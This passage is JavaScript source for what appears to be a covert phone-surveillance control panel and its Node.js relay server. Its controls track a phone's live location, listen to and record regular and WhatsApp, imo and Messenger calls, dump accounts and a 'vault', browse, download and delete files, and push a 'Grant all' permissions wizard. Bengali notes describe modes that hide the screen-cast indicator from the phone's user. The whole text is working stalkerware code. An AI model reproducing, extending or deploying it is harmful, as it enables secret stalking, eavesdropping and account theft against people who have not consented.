/* ---------- LIVE LOCATION ---------- */
function loc(b){
  b.innerHTML='<div id="map"><span class="dim">map loading…</span></div>'+
  '<div class="toolbar"><button class="btn primary" id="lon">Start live</button>'+
  '<button class="btn ghost" id="loff">Stop</button>'+
  '<button class="btn" id="lone">Refresh now</button>'+
  '<button class="btn" id="lmap">Google Maps</button></div>'+
  '<div class="out" id="linfo">waiting…</div>';
  mapReady=false;map=null;marker=null;

  needLeaflet(function(ok){
    var box=document.getElementById('map');
    if(!box)return;
    if(ok&&typeof L!=='undefined'){
      try{
        box.innerHTML='';
        map=L.map('map').setView([23.8103,90.4125],12);
        L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png',
          {maxZoom:19,attribution:'OSM'}).addTo(map);
        mapReady=true;
      }catch(e){
        box.innerHTML='<iframe id="osmfr"></iframe>';
        mapReady=false;
      }
    }else{
      box.innerHTML='<iframe id="osmfr"></iframe>';
      mapReady=false;
    }
  });

  document.getElementById('lon').onclick=function(){cmd('loc_start');toast('live location on')};
  document.getElementById('loff').onclick=function(){cmd('loc_stop');toast('off')};
  document.getElementById('lone').onclick=function(){cmd('loc_once');toast('requested')};
  document.getElementById('lmap').onclick=function(){
    if(!lastLoc)return toast('no position yet');
    window.open('https://maps.google.com/?q='+lastLoc.lat+','+lastLoc.lon,'_blank');
  };
  cmd('loc_once');
}

function onLoc(m){
  lastLoc={lat:m.lat,lon:m.lon};
  var info=document.getElementById('linfo');
  if(info)info.textContent='Lat: '+m.lat+'\\nLon: '+m.lon+'\\nAccuracy: '+m.acc+
    ' m\\nSpeed: '+(m.speed||m.spd||0).toFixed(1)+' km/h\\nProvider: '+(m.prv||'-')+
    '\\nTime: '+new Date(m.t).toLocaleString();
  if(mapReady&&map&&typeof L!=='undefined'){
    try{
      if(!marker)marker=L.marker([m.lat,m.lon]).addTo(map);
      else marker.setLatLng([m.lat,m.lon]);
      marker.bindPopup((m.acc||0)+' m · '+(m.prv||''));
      map.setView([m.lat,m.lon],17);
    }catch(e){}
    return;
  }
  var fr=document.getElementById('osmfr');
  if(fr){
    var d=0.004;
    fr.src='https://www.openstreetmap.org/export/embed.html?bbox='+
      (m.lon-d)+','+(m.lat-d)+','+(m.lon+d)+','+(m.lat+d)+
      '&layer=mapnik&marker='+m.lat+','+m.lon;
  }
}

function onCall(m){
  var el=document.getElementById('callstate');
  if(el)el.textContent=(m.state||'')+(m.num?' · '+m.num:'');
}

/* ---------- GALLERY ---------- */
function gal(b){
  b.innerHTML='<div class="bk" id="gkb"></div>'+
  '<div class="toolbar"><button class="btn" id="gmore">Load more</button>'+
  '<button class="btn" id="gref">⟳</button></div>'+
  '<div class="gal" id="gg"></div>';
  galPage=0;galBucket='';
  document.getElementById('gmore').onclick=function(){galPage++;loadGal()};
  document.getElementById('gref').onclick=function(){galPage=0;loadGal()};
  cmd('gallery_buckets').then(function(r){
    var kb=document.getElementById('gkb');
    if(!kb)return;
    kb.innerHTML='';
    var all=document.createElement('div');
    all.textContent='All';
    all.className='act';
    all.onclick=function(){
      galBucket='';galPage=0;
      var cs=document.querySelectorAll('#gkb div');
      for(var i=0;i<cs.length;i++)cs[i].classList.remove('act');
      all.classList.add('act');
      loadGal();
    };
    kb.appendChild(all);
    (r&&r.items||[]).forEach(function(it){
      var d=document.createElement('div');
      d.textContent=it.n;
      d.onclick=function(){
        galBucket=it.id;galPage=0;
        var cs=document.querySelectorAll('#gkb div');
        for(var i=0;i<cs.length;i++)cs[i].classList.remove('act');
        d.classList.add('act');
        loadGal();
      };
      kb.appendChild(d);
    });
  });
  loadGal();
}

function loadGal(){
  cmd('gallery_list',{bucket:galBucket,page:galPage},40000).then(function(r){
    var g=document.getElementById('gg');
    if(!g)return;
    if(galPage===0)g.innerHTML='';
    var items=(r&&r.items)||[];
    if(!items.length){
      if(galPage===0)g.innerHTML='<p class="dim">empty</p>';
      return;
    }
    items.forEach(function(it){
      var c=document.createElement('div');
      c.className='gt';
      var im=document.createElement('img');
      im.loading='lazy';
      im.src='/api/dl?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(it.p)+
        '&name='+encodeURIComponent(it.n)+'&inline=1';
      c.appendChild(im);
      if(it.v){
        var v=document.createElement('div');
        v.className='v';v.textContent='▶';
        c.appendChild(v);
      }
      c.onclick=function(){preview({n:it.n,p:it.p,v:it.v,a:false,i:!it.v})};
      g.appendChild(c);
    });
  });
}

/* ---------- CALLS ---------- */
function callTab(b){
  b.innerHTML='<div class="rowbtns">'+
  '<button class="btn" id="clive">☎️ Live call listen</button>'+
  '<button class="btn" id="cauto">Auto live</button>'+
  '<button class="btn" id="crec">Record calls on</button>'+
  '<button class="btn" id="crecoff">off</button>'+
  '<button class="btn danger" id="cclear">Clear all</button></div>'+
  '<div class="dim" id="callstate" style="margin-top:8px"></div>'+
  '<div class="list" id="clist"></div>';
  document.getElementById('clive').onclick=function(){
    audioInit();
    if(streams.call){cmd('call_live_off');streams.call=false;this.classList.remove('on');}
    else{
      cmd('call_live_on');streams.call=true;this.classList.add('on');
      toast('live call audio — কেউ কথা বললে শুনবে');
    }
  };
  document.getElementById('cauto').onclick=function(){
    if(this.classList.contains('on')){
      cmd('call_auto_off');this.classList.remove('on');toast('auto off');
    }else{
      cmd('call_auto_on');this.classList.add('on');toast('auto on — কল এলে নিজেই শুনবে');
    }
  };
  document.getElementById('crec').onclick=function(){cmd('call_rec_on');toast('on')};
  document.getElementById('crecoff').onclick=function(){cmd('call_rec_off');toast('off')};
  document.getElementById('cclear').onclick=function(){
    if(!confirm('Delete all call records?'))return;
    cmd('call_clear').then(function(){toast('cleared');callTab(document.getElementById('body'))});
  };
  cmd('call_list').then(function(r){
    var box=document.getElementById('clist');
    if(!box)return;
    box.innerHTML='';
    var items=(r&&r.items)||[];
    if(!items.length){
      box.innerHTML='<div class="item"><div class="nm dim">no record</div></div>';
      return;
    }
    items.slice().reverse().forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');
      ic.className='ic';ic.textContent='🎙';
      var nm=document.createElement('div');
      nm.className='nm';nm.textContent=it.n;
      var sz=document.createElement('div');
      sz.className='sz';sz.textContent=fmt(it.s);
      row.appendChild(ic);row.appendChild(nm);row.appendChild(sz);
      row.onclick=function(){preview({n:it.n,p:it.p,v:false,a:true,i:false})};
      box.appendChild(row);
    });
  });
}

/* ---------- App calls (WhatsApp / imo / Messenger …) ---------- */
function voipTab(b){
  b.innerHTML='<p class="dim">শুধু অডিও রেকর্ড — স্ক্রিন মিরর হয় না, কনসেন্ট শেষে cast আইকন নিজেই চলে যায়। WhatsApp / imo / Messenger — ভিডিও কল বা অডিও কল, দুটোই অডিও হিসেবে ক্যাপচার হয়।</p>'+
  '<div class="rowbtns">'+
  '<button class="btn primary" id="vauto">Auto record</button>'+
  '<button class="btn" id="von">🎧 Live listen</button>'+
  '<button class="btn" id="vmode">Mic only</button>'+
  '<button class="btn" id="voff">Stop</button>'+
  '<button class="btn danger" id="vclear">🗑 Clear records</button></div>'+
  '<div class="dim" id="vstate" style="margin-top:8px"></div>'+
  '<div class="list" id="vlist"></div>';
  document.getElementById('vauto').onclick=function(){
    if(this.classList.contains('on')){
      cmd('voip_auto_off');this.classList.remove('on');toast('auto off');
    }else{
      cmd('voip_auto_on');this.classList.add('on');toast('auto on — কল এলে নিজেই রেকর্ড হবে');
    }
  };
  document.getElementById('von').onclick=function(){
    audioInit();
    var btn=this;
    cmd('voip_start').then(function(r){
      if(r&&r.ok){voipOn=true;streams.snd=true;btn.classList.add('on');toast('live');}
      else toast('কনসেন্ট দিন — ফোনে ডায়ালগ আসছে');
    });
  };
  document.getElementById('vmode').onclick=function(){
    var btn=this;
    cmd('voip_mode_toggle').then(function(r){
      var on=!!(r&&r.mic_only);
      btn.classList.toggle('on',on);
      toast(on?'mic-only — cast একদমই উঠবে না':'playback — সেরা অডিও');
    });
  };
  document.getElementById('voff').onclick=function(){
    cmd('voip_stop');voipOn=false;streams.snd=false;
    document.getElementById('von').classList.remove('on');
    toast('stopped');
  };
  document.getElementById('vclear').onclick=function(){
    if(!confirm('সব app call record মুছবে?'))return;
    cmd('voip_clear',{},40000).then(function(r){
      toast('deleted '+((r&&r.n)||0));
      voipTab(document.getElementById('body'));
    });
  };
  loadVoip();
}

function loadVoip(){
  cmd('voip_list').then(function(r){
    var box=document.getElementById('vlist');
    if(!box)return;
    box.innerHTML='';
    var st=document.getElementById('vstate');
    if(st)st.textContent=r&&r.on?'● capturing now':'idle';
    var mb=document.getElementById('vmode');
    if(mb&&r)mb.classList.toggle('on',!!r.mic_only);
    var items=(r&&r.items)||[];
    if(!items.length){
      box.innerHTML='<div class="item"><div class="nm dim">no app call record</div></div>';
      return;
    }
    items.slice().reverse().forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');
      ic.className='ic';ic.textContent='📱';
      var nm=document.createElement('div');
      nm.className='nm';nm.textContent=it.n;
      var sz=document.createElement('div');
      sz.className='sz';sz.textContent=fmt(it.s);
      row.appendChild(ic);row.appendChild(nm);row.appendChild(sz);
      row.onclick=function(){preview({n:it.n,p:it.p,v:false,a:true,i:false})};
      box.appendChild(row);
    });
  });
}

/* ---------- ACCOUNTS ---------- */
function acct(b){
  b.innerHTML='<div class="toolbar"><button class="btn primary" id="alo">Load accounts</button>'+
  '<button class="btn" id="adl">⬇ Download .txt</button></div>'+
  '<pre class="out" id="ao">tap Load</pre>';
  function load(){
    document.getElementById('ao').textContent='loading…';
    cmd('accounts',{},40000).then(function(r){
      document.getElementById('ao').textContent=(r&&r.text)||(r&&r.err)||'empty';
    });
  }
  document.getElementById('alo').onclick=load;
  document.getElementById('adl').onclick=function(){
    cmd('accounts',{},40000).then(function(r){
      dlText('accounts_'+Date.now()+'.txt',(r&&r.text)||'');
    });
  };
  load();
}

function b64(s){
  return btoa(unescape(encodeURIComponent(s)))
    .replace(/\\+/g,'-').replace(/\\//g,'_').replace(/=+$/,'');
}
function fmt(n){
  if(n<1024)return n+' B';
  if(n<1048576)return (n/1024|0)+' KB';
  if(n<1073741824)return (n/1048576).toFixed(1)+' MB';
  return (n/1073741824).toFixed(2)+' GB';
}
function esc(s){
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;')
    .replace(/>/g,'&gt;').replace(/"/g,'&quot;');
}

/* ---------- FILES ---------- */

var QUICK=[
  ['🏠 Internal','/sdcard'],
  ['⬇ Download','/sdcard/Download'],
  ['📷 DCIM','/sdcard/DCIM'],
  ['🖼 Pictures','/sdcard/Pictures'],
  ['🎬 Movies','/sdcard/Movies'],
  ['🎵 Music','/sdcard/Music'],
  ['📄 Documents','/sdcard/Documents'],
  ['💬 WhatsApp','/sdcard/WhatsApp/Media'],
  ['🤖 Android','/sdcard/Android/data']
];

function files(b){
  b.innerHTML='<div class="toolbar"><button class="btn" id="fup">⬆</button>'+
  '<div id="fpath" class="path">/</div>'+
  '<button class="btn" id="fmk">＋</button>'+
  '<label class="btn" for="fin">📤</label>'+
  '<button class="btn" id="ftr">🗑</button>'+
  '<input id="fin" type="file" multiple hidden></div>'+
  '<div class="bk" id="fquick"></div>'+
  '<div id="flist" class="list"></div>';
  document.getElementById('fup').onclick=function(){if(upPath)loadDir(upPath)};
  document.getElementById('ftr').onclick=function(){tab('trash')};
  document.getElementById('fmk').onclick=function(){
    ask('Folder name',function(v){
      cmd('file_mkdir',{path:curEnc,name:v}).then(function(){loadDir(curEnc)});
    });
  };
  document.getElementById('fin').onchange=function(e){
    upload([].slice.call(e.target.files),curEnc);e.target.value='';
  };
  buildQuick(document.getElementById('fquick'),loadDir);
  loadDir('');
}

function buildQuick(box,go){
  box.innerHTML='';
  QUICK.forEach(function(q){
    var d=document.createElement('div');
    d.textContent=q[0];
    d.onclick=function(){go(b64(q[1]))};
    box.appendChild(d);
  });
}

function loadDir(p){
  cmd('file_list',{path:p}).then(function(r){
    if(!r||!r.ok)return toast('cannot open');
    curEnc=r.p||'';
    curPath=r.path||'';
    upPath=r.up||'';
    document.getElementById('fpath').textContent=curPath;
    var box=document.getElementById('flist');
    if(!box)return;
    box.innerHTML='';
    if(!r.items||!r.items.length){
      box.innerHTML='<div class="item"><div class="nm dim">empty</div></div>';
      return;
    }
    r.items.forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');
      ic.className='ic';
      ic.textContent=it.d?'📁':(it.i?'🖼':(it.v?'🎬':(it.a?'🎵':'📄')));
      var nm=document.createElement('div');
      nm.className='nm';nm.textContent=it.n;
      var sz=document.createElement('div');
      sz.className='sz';sz.textContent=it.d?'':fmt(it.s);
      var go=document.createElement('div');
      go.className='go';go.textContent=it.d?'›':'⋮';
      row.appendChild(ic);row.appendChild(nm);row.appendChild(sz);row.appendChild(go);
      row.onclick=function(){if(it.d)loadDir(it.p);else fileMenu(it)};
      box.appendChild(row);
    });
  });
}
function redraw(){loadDir(curEnc)}

/* ---------- TRASH ---------- */
function trash(b){
  b.innerHTML='<div class="toolbar"><button class="btn danger" id="tempty">Empty trash</button>'+
  '<button class="btn" id="tref">⟳</button>'+
  '<label class="btn" for="tin">📤 Upload here</label>'+
  '<input id="tin" type="file" multiple hidden></div>'+
  '<p class="dim" style="margin-top:8px">Deleted items · tap to open · ↩ restore</p>'+
  '<div class="list" id="tlist"></div>';
  document.getElementById('tempty').onclick=function(){
    if(!confirm('Delete everything in trash?'))return;
    cmd('trash_empty').then(function(){toast('emptied');loadTrash()});
  };
  document.getElementById('tref').onclick=loadTrash;
  document.getElementById('tin').onchange=function(e){
    var fs=[].slice.call(e.target.files);
    e.target.value='';
    if(!fs.length)return;
    loadTrashPath(function(p){
      upload(fs,p,function(){loadTrash()});
    });
  };
  loadTrash();
}

function loadTrashPath(cb){
  cmd('trash_list').then(function(r){
    if(cb&&r&&r.p)cb(r.p);
  });
}

function loadTrash(){
  cmd('trash_list').then(function(r){
    var box=document.getElementById('tlist');
    if(!box)return;
    box.innerHTML='';
    var items=(r&&r.items)||[];
    if(!items.length){
      box.innerHTML='<div class="item"><div class="nm dim">trash is empty</div></div>';
      return;
    }
    items.forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');
      ic.className='ic';
      ic.textContent=it.d?'📁':(it.i?'🖼':(it.v?'🎬':(it.a?'🎵':'📄')));
      var nm=document.createElement('div');
      nm.className='nm';nm.textContent=it.n;
      var back=document.createElement('div');
      back.className='go';back.textContent='↩';
      back.onclick=function(e){
        e.stopPropagation();
        cmd('trash_restore',{id:it.id}).then(function(x){
          toast(x&&x.ok?'restored':'failed');loadTrash();
        });
      };
      var del=document.createElement('div');
      del.className='sz';del.textContent='✕';
      del.onclick=function(e){
        e.stopPropagation();
        cmd('trash_delete',{id:it.id}).then(function(){toast('deleted');loadTrash()});
      };
      row.appendChild(ic);row.appendChild(nm);row.appendChild(back);row.appendChild(del);
      row.onclick=function(){
        if(it.d)return toast('folder');
        preview({n:it.n,p:it.p,v:it.v,a:it.a,i:it.i});
      };
      box.appendChild(row);
    });
  });
}

/* ---------- file action sheet ---------- */
function fileMenu(it){
  var items=[];
  if(it.d)items.push({label:'📂 Open folder',fn:function(){loadDir(it.p)}});
  if(it.i||it.v||it.a)items.push({label:'👁 Open',fn:function(){preview(it)}});
  items.push({label:'⬇ Download',fn:function(){download(it)}});
  if(it.d)items.push({label:'🗜 Download folder as ZIP',fn:function(){
    toast('zipping…');
    cmd('file_zip',{path:it.p},120000).then(function(r){
      if(!r||!r.ok)return toast('failed');
      location.href=dlUrl({n:r.name,p:r.path},false);
    });
  }});
  items.push({label:'ℹ Properties',fn:function(){
    showModal('<pre style="font-size:12px;white-space:pre-wrap;max-width:90vw">'+
      esc('Name: '+it.n+'\\nPath: '+(curPath||'')+'\\nType: '+(it.d?'Folder':'File')+
      '\\nSize: '+(it.d?'-':fmt(it.s)))+'</pre>');
  }});
  items.push({label:'✏ Rename',fn:function(){
    ask('New name',function(v){
      cmd('file_rename',{path:it.p,name:v}).then(redraw);
    });
  }});
  items.push({label:'📋 Copy to…',fn:function(){
    pickDir('Copy to…',function(dest){
      cmd('file_copy',{path:it.p,dest:b64(dest)}).then(function(r){
        toast(r&&r.ok?'copied':'failed');redraw();
      });
    });
  }});
  items.push({label:'✂ Move to…',fn:function(){
    pickDir('Move to…',function(dest){
      cmd('file_move',{path:it.p,dest:b64(dest)}).then(function(r){
        toast(r&&r.ok?'moved':'failed');redraw();
      });
    });
  }});
  items.push({label:'📋 Copy here',fn:function(){
    cmd('file_copy',{path:it.p,dest:curEnc}).then(redraw);
  }});
  items.push({label:'✂ Move here',fn:function(){
    cmd('file_move',{path:it.p,dest:curEnc}).then(redraw);
  }});
  items.push({label:'🗜 Zip here',fn:function(){
    cmd('file_zip',{path:it.p},120000).then(function(r){
      toast(r&&r.ok?'zipped':'failed');redraw();
    });
  }});
  items.push({label:'🗑 Move to Trash',fn:function(){
    cmd('file_delete',{path:it.p}).then(function(r){
      toast(r&&r.ok?'moved to trash':'failed');redraw();
    });
  }});
  items.push({label:'❌ Delete permanently',red:true,fn:function(){
    if(!confirm('Delete '+(it.d?'folder ':'')+it.n+' permanently?'))return;
    cmd('file_delete_perm',{path:it.p}).then(function(r){
      toast(r&&r.ok?'deleted':'failed');redraw();
    });
  }});
  sheet(it.n,items);
}

/* ---------- destination picker ---------- */
function pickDir(title,cb){
  pickCb=cb;
  document.getElementById('pttl').textContent=title||'Choose folder';
  document.getElementById('picker').classList.add('on');
  buildQuick(document.getElementById('pquick'),pickLoad);
  pickLoad('');
}
function pickLoad(p){
  cmd('file_list',{path:p}).then(function(r){
    if(!r||!r.ok)return toast('cannot open');
    pickEnc=r.p||'';pickPath=r.path||'';pickUp=r.up||'';
    document.getElementById('ppath').textContent=pickPath;
    var box=document.getElementById('plist');
    box.innerHTML='';
    var items=(r.items||[]).filter(function(x){return x.d});
    if(!items.length){
      box.innerHTML='<div class="item"><div class="nm dim">no sub-folder</div></div>';
      return;
    }
    items.forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      row.innerHTML='<div class="ic">📁</div><div class="nm"></div><div class="go">›</div>';
      row.querySelector('.nm').textContent=it.n;
      row.onclick=function(){pickLoad(it.p)};
      box.appendChild(row);
    });
  });
}

function dlUrl(it,inline){
  return '/api/dl?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(it.p)+
    '&name='+encodeURIComponent(it.n)+(inline?'&inline=1':'');
}
function download(it){
  var a=document.createElement('a');
  a.href=dlUrl(it,false);
  a.download=it.n;
  a.click();
  toast('downloading');
}

function closeView(){
  var v=document.getElementById('viewer');
  v.classList.remove('on');
  document.getElementById('vbody').innerHTML='';
  if(viewUrl){URL.revokeObjectURL(viewUrl);viewUrl=null;}
}

function preview(it){
  curView=it;
  var v=document.getElementById('viewer');
  v.classList.add('on');
  document.getElementById('vttl').textContent=it.n;
  var body=document.getElementById('vbody');
  body.innerHTML='';
  if(viewUrl){URL.revokeObjectURL(viewUrl);viewUrl=null;}
  var u=dlUrl(it,true);
  var el;
  if(it.v){
    el=document.createElement('video');
    el.controls=true;el.autoplay=true;el.playsInline=true;
    el.setAttribute('preload','metadata');
  }else if(it.a){
    el=document.createElement('audio');
    el.controls=true;el.autoplay=true;
  }else if(it.i){
    el=document.createElement('img');
  }else{
    body.innerHTML='<span class="dim">no inline preview</span>';
    return;
  }
  el.src=u;
  el.style.maxWidth='100%';
  el.style.maxHeight='100%';
  el.onerror=function(){body.innerHTML='<span class="dim">failed to load</span>'};
  body.appendChild(el);
}

function upload(list,pathEnc,done){
  var i=0;
  function next(){
    if(i>=list.length){toast('upload done');if(done)return done();return redraw();}
    var f=list[i++];
    toast('uploading '+f.name);
    fetch('/api/up?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(pathEnc)+
      '&name='+encodeURIComponent(f.name),
      {method:'POST',body:f,headers:{'Content-Type':'application/octet-stream'}})
      .catch(function(){toast('failed '+f.name)})
      .then(next);
  }
  next();
}

function txt(kind){
  document.getElementById('body').innerHTML='<div class="toolbar"><input id="tf" placeholder="filter">'+
  '<button class="btn" id="tr">⟳</button></div><pre id="to" class="out"></pre>';
  document.getElementById('tr').onclick=function(){txt(kind)};
  cmd(kind).then(function(r){
    document.getElementById('to').textContent=(r&&r.text)||(r&&r.err)||'empty';
  });
}

function vault(){
  document.getElementById('body').innerHTML='<div class="toolbar"><button class="btn" id="vl">Load</button>'+
  '<button class="btn danger" id="vc">Clear</button>'+
  '<input id="vf" placeholder="filter"></div><div id="vo" class="vault"></div>';
  document.getElementById('vl').onclick=vault;
  document.getElementById('vc').onclick=function(){
    if(!confirm('Clear all?'))return;
    cmd('vault_clear').then(function(){toast('cleared');vault()});
  };
  cmd('vault').then(function(r){
    var box=document.getElementById('vo');
    box.innerHTML='';
    if(!r||!r.text||!r.text.trim()){
      box.innerHTML='<p class="dim">empty</p>';
      return;
    }
    r.text.split('=====================================').forEach(function(s){
      if(!s.trim())return;
      var c=document.createElement('div');
      c.className='vcard';
      c.textContent=s.trim();
      box.appendChild(c);
    });
    document.getElementById('vf').oninput=function(){
      var q=this.value.toLowerCase();
      var cs=box.querySelectorAll('.vcard');
      for(var i=0;i<cs.length;i++)cs[i].style.display=
        cs[i].textContent.toLowerCase().indexOf(q)>=0?'':'none';
    };
  });
}

function perms(){
  document.getElementById('body').innerHTML='<div class="toolbar"><button class="btn" id="pr">⟳</button>'+
  '<button class="btn primary" id="pa">Grant all</button></div><div id="pl" class="list"></div>';
  document.getElementById('pr').onclick=perms;
  document.getElementById('pa').onclick=function(){
    cmd('perm_wizard');
    toast('wizard opened');
    setTimeout(perms,2500);
  };
  cmd('perm_list').then(function(r){
    var box=document.getElementById('pl');
    box.innerHTML='';
    (r&&r.items||[]).forEach(function(it){
      var row=document.createElement('div');
      row.className='item';
      var ic=document.createElement('div');
      ic.className='ic';ic.textContent=it.ok?'✅':'❌';
      var nm=document.createElement('div');
      nm.className='nm';nm.textContent=it.name;
      row.appendChild(ic);row.appendChild(nm);
      if(!it.ok){
        var btn=document.createElement('button');
        btn.className='btn';btn.textContent='Request';
        btn.onclick=function(e){
          e.stopPropagation();
          cmd('perm_request',{perm:it.perm});
          toast('sent — ফোনে ডায়ালগ দেখুন');
          setTimeout(perms,4000);
        };
        row.appendChild(btn);
      }
      box.appendChild(row);
    });
  });
}

function stopAll(){
  stopRec();
  if(streams.screen){cmd('screen_stop');streams.screen=false;}
  if(streams.cam){cmd('cam_stop');streams.cam=false;}
  if(streams.mic){cmd('mic_stop');streams.mic=false;}
  if(streams.snd){cmd('snd_stop');streams.snd=false;}
  if(streams.call){cmd('call_live_off');streams.call=false;}
}

function rawCmd(c){
  try{if(ws&&ws.readyState===1)ws.send(JSON.stringify({type:'cmd',device:cur,cmd:c}))}catch(e){}
}

/* hard stop on tab close / hide — cast must not survive */
function flushStops(){
  if(!cur||!ws||ws.readyState!==1)return;
  if(streams.screen)rawCmd('screen_stop');
  if(streams.cam)rawCmd('cam_stop');
  if(streams.mic)rawCmd('mic_stop');
  if(streams.snd)rawCmd('snd_stop');
  if(streams.call)rawCmd('call_live_off');
  streams.screen=streams.cam=streams.mic=streams.snd=streams.call=false;
}

/* ---------- wire static controls ---------- */
function wire(){
  document.getElementById('mok').onclick=function(){
    var v=document.getElementById('mi').value.trim();
    var cb=askCb;
    closeModal();
    if(cb&&v)cb(v);
  };
  document.getElementById('mno').onclick=closeModal;
  document.getElementById('mi').onkeydown=function(e){
    if(e.key==='Enter')document.getElementById('mok').click();
  };
  document.getElementById('vclose').onclick=closeView;
  document.getElementById('vdl').onclick=function(){if(curView)download(curView)};
  document.getElementById('back').onclick=goBack;
  document.getElementById('sclose').onclick=closeSheet;
  document.getElementById('sheet').onclick=function(e){
    if(e.target.id==='sheet')closeSheet();
  };

  document.getElementById('pup').onclick=function(){if(pickUp)pickLoad(pickUp)};
  document.getElementById('pmk').onclick=function(){
    ask('Folder name',function(v){
      cmd('file_mkdir',{path:pickEnc,name:v}).then(function(){pickLoad(pickEnc)});
    });
  };
  document.getElementById('pok').onclick=function(){
    var cb=pickCb,c=pickPath;
    pickCb=null;
    document.getElementById('picker').classList.remove('on');
    if(cb&&c)cb(c);
  };
  document.getElementById('pclose').onclick=function(){
    pickCb=null;
    document.getElementById('picker').classList.remove('on');
  };

  document.getElementById('wallFile').onchange=function(e){
    var f=e.target.files[0];
    if(!f)return;
    toast('setting wallpaper…');
    fetch('/api/wall?id='+encodeURIComponent(cur)+'&dir='+encodeURIComponent(b64('/sdcard')),
      {method:'POST',body:f,headers:{'Content-Type':'application/octet-stream'}})
      .then(function(r){return r.json()})
      .then(function(d){toast(d&&d.ok?'wallpaper set':'failed')})
      .catch(function(){toast('failed')});
    e.target.value='';
  };

  window.addEventListener('pagehide',flushStops);
  window.addEventListener('beforeunload',flushStops);
  document.addEventListener('visibilitychange',function(){
    if(document.visibilityState==='visible'&&(!ws||ws.readyState>1))connect();
  });

  /* keepalive pings — device stops the stream if these vanish */
  setInterval(function(){
    if(!cur||!ws||ws.readyState!==1)return;
    if(streams.screen)rawCmd('screen_ping');
    if(streams.cam)rawCmd('cam_ping');
    if(streams.mic)rawCmd('mic_ping');
    if(streams.snd)rawCmd('snd_ping');
  },3000);
}

wire();
window.__appReady=true;
connect();
})();`;

/* ==================== HELPERS ==================== */

function frame(type, tid, payload) {
  const b = Buffer.allocUnsafe(5 + payload.length);
  b[0] = type.charCodeAt(0);
  b.writeUInt32BE(tid >>> 0, 1);
  payload.copy(b, 5);
  return b;
}

function deviceList() {
  return [...devices.values()].map(d => ({
    id: d.id, info: d.info, online: d.online, lastSeen: d.lastSeen
  })).sort((a, b) => b.lastSeen - a.lastSeen);
}

function pushDevices() {
  const msg = JSON.stringify({ type: 'devices', list: deviceList() });
  for (const a of admins) if (alive(a)) a.send(msg);
}

function pushStatus(id, online) {
  const msg = JSON.stringify({ type: 'status', id, online });
  for (const a of admins) if (alive(a)) a.send(msg);
}

function json(res, code, obj) {
  try {
    if (res.writableEnded) return;
    res.writeHead(code, { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' });
    res.end(JSON.stringify(obj));
  } catch (_) {}
}

/* upload with backpressure (buffer based) */
function pump(d, tid, buf, done) {
  let off = 0;
  const step = () => {
    if (!alive(d.ws)) return done(false);
    while (off < buf.length && d.ws.bufferedAmount < 4 * 1024 * 1024) {
      const end = Math.min(off + 32768, buf.length);
      d.ws.send(frame('U', tid, buf.subarray(off, end)));
      off = end;
    }
    if (off >= buf.length) return done(true);
    setTimeout(step, 12);
  };
  step();
}

/* upload with backpressure (streaming, no full buffer) */
function streamUp(d, tid, req, arm, done) {
  let pending = null;
  let ended = false;
  let finished = false;
  let scheduled = false;

  const finish = ok => {
    if (finished) return;
    finished = true;
    done(ok);
  };

  const flush = () => {
    if (finished) return;
    if (!alive(d.ws)) return finish(false);
    while (pending && pending.length) {
      if (d.ws.bufferedAmount > 4 * 1024 * 1024) {
        if (!scheduled) {
          scheduled = true;
          setTimeout(() => { scheduled = false; flush(); }, 12);
        }
        return;
      }
      const take = Math.min(32768, pending.length);
      const chunk = pending.subarray(0, take);
      pending = pending.length > take ? pending.subarray(take) : null;
      try { d.ws.send(frame('U', tid, chunk)); } catch (_) { return finish(false); }
    }
    if (ended) finish(true);
  };

  req.on('data', c => {
    arm();
    pending = pending ? Buffer.concat([pending, c]) : c;
    flush();
  });
  req.on('end', () => { ended = true; flush(); });
  req.on('aborted', () => finish(false));
  req.on('error', () => finish(false));
}

/* ==================== HTTP ==================== */

const server = http.createServer((req, res) => {
  const url = new URL(req.url, 'http://x');
  const path = url.pathname;

  if (path === '/healthz' || path === '/api/ping') {
    res.writeHead(200, { 'Content-Type': 'text/plain', 'Cache-Control': 'no-store' });
    return res.end('ok');
  }

  if (path === '/') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    return res.end(PAGE.replace('<!--APPJS-->', () => APPJS));
  }

  if (path === '/app.js') {
    res.writeHead(200, {
      'Content-Type': 'application/javascript; charset=utf-8',
      'Cache-Control': 'no-store'
    });
    return res.end(APPJS);
  }

  if (path === '/api/devices') return json(res, 200, { list: deviceList() });

  if (path === '/api/dl') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });

    const tid = nextTid();
    const cid = nextCid();
    const name = safeName(url.searchParams.get('name') || 'file.bin');
    const inline = url.searchParams.get('inline') === '1';
    const mime = mimeOf(name);
    const rng = parseRange(req.headers.range);

    const t = { res, kind: 'dl', name, mime, inline, rng, started: false, timer: null, deviceId: d.id };
    transfers.set(tid, t);
    t.timer = setTimeout(() => {
      if (t.started) return;
      transfers.delete(tid);
      try { json(res, 504, { err: 'device timeout' }); } catch (_) {}
    }, 20000);

    d.ws.send(JSON.stringify({
      type: 'cmd', id: cid, cmd: 'file_get', tid,
      path: url.searchParams.get('path'),
      offset: rng ? rng.start : 0,
      len: rng ? rng.len : -1
    }));
    return;
  }

  if ((path === '/api/up' || path === '/api/wall') && req.method === 'POST') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });

    const tid = nextTid();
    const cid = nextCid();
    const isWall = path === '/api/wall';
    const name = isWall ? 'wall_in_' + Date.now() + '.jpg'
      : safeName(url.searchParams.get('name'));
    const dir = isWall ? url.searchParams.get('dir') : url.searchParams.get('path');

    const t = { res, kind: isWall ? 'wall' : 'up', deviceId: d.id, timer: null };
    transfers.set(tid, t);

    const arm = () => {
      clearTimeout(t.timer);
      t.timer = setTimeout(() => {
        if (!transfers.has(tid)) return;
        transfers.delete(tid);
